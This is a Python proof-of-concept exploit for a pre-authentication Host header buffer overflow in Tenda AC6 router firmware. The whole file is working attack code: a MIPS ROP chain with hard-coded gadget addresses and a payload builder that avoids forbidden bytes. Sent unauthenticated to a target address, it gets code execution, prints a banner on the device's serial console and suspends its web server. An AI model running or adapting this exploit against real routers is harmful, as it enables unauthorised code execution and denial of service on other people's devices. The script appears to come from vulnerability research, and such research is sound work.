#!/usr/bin/env python3
# Tenda AC6 V5.0 V02.03.01.110: pre-auth Host overflow -> print ASCII-art banner on UART.
# One unauthenticated request makes the device render a multi-line "l33dacted" banner on its
# serial console, then cleanly suspends httpd (no reboot).
#
# Why this is non-trivial: the Host header is stored with strdup and copied with
# strncpy(dst, Host, strlen(Host)), so the payload cannot contain 0x00/0x0d/0x0a. ASCII art
# needs newlines (0x0a), which are forbidden. Trick: deliver the art as ONE null-terminated,
# newline-free blob (lines joined by a '#' placeholder), then have the ROP chain PATCH 0x0a
# over each placeholder in memory (sb gadget, value 0x0a coming from an `addiu a0,zero,0xa`
# instruction immediate, never from the payload), and finally diag_write_string() the blob.
#
# Chain (all gadget/func addresses are null-free):
#   stage A  0x80205ef0  addiu a0,zero,0xa ; reload s0/s1/s2 ; jr ra   (a0=0x0a; preload
#            s1=diag_write_string, s2=&blob which survive the whole chain)
#   per '\n' 0x800b767c  lw v1,0x14(sp) ; jr ra        (v1 = &placeholder_i, keeps a0/s1/s2)
#            0x80017d70  sb a0,(v1)     ; jr ra        (store 0x0a over placeholder_i)
#   stage P  0x800915b4  jalr s1 ; move a0,s2 ; ...     (diag_write_string(&blob))
#   stage S  0x800915b4  jalr s1 ; move a0,s2 ; ...     (cyg_thread_suspend(&httpd TCB))
#
# Runtime stack: Host copy lands at 0x805d4ae0 (no ASLR).

import socket, struct, sys

TARGET = sys.argv[1] if len(sys.argv) > 1 else "192.168.0.1"
def le(x): return struct.pack("<I", x)

BUF        = 0x805d4ae0      # where the Host copy lands
A0_0A      = 0x80205ef0      # addiu a0,zero,0xa ; lw ra,0x3c(sp); lw s2,0x38; s1,0x34; s0,0x30; jr ra; +0x40
G_SETV1    = 0x800b767c      # lw v1,0x14(sp) ; lw ra,0x24(sp) ; jr ra ; +0x28   (a0/s1/s2 preserved)
G_SB       = 0x80017d70      # sb a0,(v1) ; lw ra,0x14(sp) ; jr ra ; +0x18       (a0/v1 preserved)
PGAD       = 0x800915b4      # jalr s1 ; move a0,s2 ; lw ra,0x24; s2,0x20; s1,0x1c; s0,0x18; jr ra; +0x28
WRITES     = 0x8021de74      # diag_write_string(a0)
SUSPEND    = 0x8021efb8      # cyg_thread_suspend(thread)
HTTPD_TCB  = 0x805ccc50      # httpd_main Cyg_Thread obj (static)

# ---- the banner (figlet "standard" l33dacted, boxed), newline-free lines ----
ART = [
 "                              _   _",
 " _ ____      ___ __   ___  __| | | |__  _   _",
 "| '_ \\ \\ /\\ / / '_ \\ / _ \\/ _` | | '_ \\| | | |",
 "| |_) \\ V  V /| | | |  __/ (_| | | |_) | |_| |",
 "| .__/ \\_/\\_/ |_| |_|\\___|\\__,_| |_.__/ \\__, |",
 "|_|                                     |___/",
 "",
 " _ __________     _            _           _",
 "| |___ /___ /  __| | __ _  ___| |_ ___  __| |",
 "| | |_ \\ |_ \\ / _` |/ _` |/ __| __/ _ \\/ _` |",
 "| |___) |__) | (_| | (_| | (__| ||  __/ (_| |",
 "|_|____/____/ \\__,_|\\__,_|\\___|\\__\\___|\\__,_|",
]
JOIN = "#"   # placeholder byte, patched to 0x0a at runtime

# build blob + remember placeholder offsets
blob = b""
holes = []
for i, line in enumerate(ART):
    blob += line.encode()
    if i != len(ART) - 1:
        holes.append(len(blob)); blob += JOIN.encode()
blob += b"\x00"   # single terminating NUL (allowed: it is the final byte)

# ---- lay out the ROP chain, tracking each gadget's sp (in payload-offset terms) ----
# A v1 address is BUF+BLOB_OFF+hole; its low byte must avoid 0x00/0x0d/0x0a, so we search
# BLOB_OFF for a placement where no 4-byte slot in the payload holds a forbidden byte.
SIZE = 2048
FORBIDDEN = (0x00, 0x0d, 0x0a)

def build(BLOB_OFF):
    p = bytearray(b"A" * SIZE)
    def put(off, val): p[off:off+4] = le(val)
    put(84, A0_0A)                   # saved ra; first gadget runs with sp = offset 88
    sp = 88
    put(sp + 0x34, WRITES)           # s1 = diag_write_string (survives to stage P)
    put(sp + 0x38, BUF + BLOB_OFF)   # s2 = &blob             (survives to stage P)
    ra_slot = sp + 0x3c
    sp += 0x40
    for h in holes:                  # per newline: SETV1(&placeholder) then SB
        put(ra_slot, G_SETV1); put(sp + 0x14, BUF + BLOB_OFF + h)
        ra_slot = sp + 0x24; sp += 0x28
        put(ra_slot, G_SB)           # sb a0(=0x0a),(v1)
        ra_slot = sp + 0x14; sp += 0x18
    put(ra_slot, PGAD)               # stage P: diag_write_string(&blob)
    put(sp + 0x1c, SUSPEND); put(sp + 0x20, HTTPD_TCB)
    ra_slot = sp + 0x24; sp += 0x28
    put(ra_slot, PGAD)               # stage S: cyg_thread_suspend(&httpd TCB)
    if sp + 0x28 > BLOB_OFF:
        return None                  # chain would overlap the blob
    p[BLOB_OFF:BLOB_OFF+len(blob)] = blob
    payload = bytes(p[:BLOB_OFF + len(blob)])
    if any(b in FORBIDDEN for b in payload[:-1]):
        return None                  # a slot/address landed on a forbidden byte
    return payload

payload = None
for off in range(1000, 1400):
    payload = build(off)
    if payload is not None:
        break
assert payload is not None, "no clean BLOB_OFF found"

s = socket.create_connection((TARGET, 80), timeout=5)
s.sendall(b"GET / HTTP/1.1\r\nHost: " + payload + b"\r\nConnection: close\r\n\r\n")
print(f"sent payload!!!")
s.close()
